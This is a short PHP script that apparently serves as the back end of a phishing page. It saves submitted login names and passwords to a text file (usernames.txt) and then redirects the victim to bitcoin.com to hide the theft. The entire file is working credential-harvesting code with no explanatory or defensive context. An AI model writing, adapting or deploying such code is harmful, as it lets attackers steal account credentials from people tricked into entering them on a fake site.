<?php

file_put_contents("usernames.txt", "Account: " . $_POST['login'] . " Pass: " . $_POST['password'] . "\n", FILE_APPEND);
ob_flush();
flush();
header('Location: https://www.bitcoin.com');
exit();
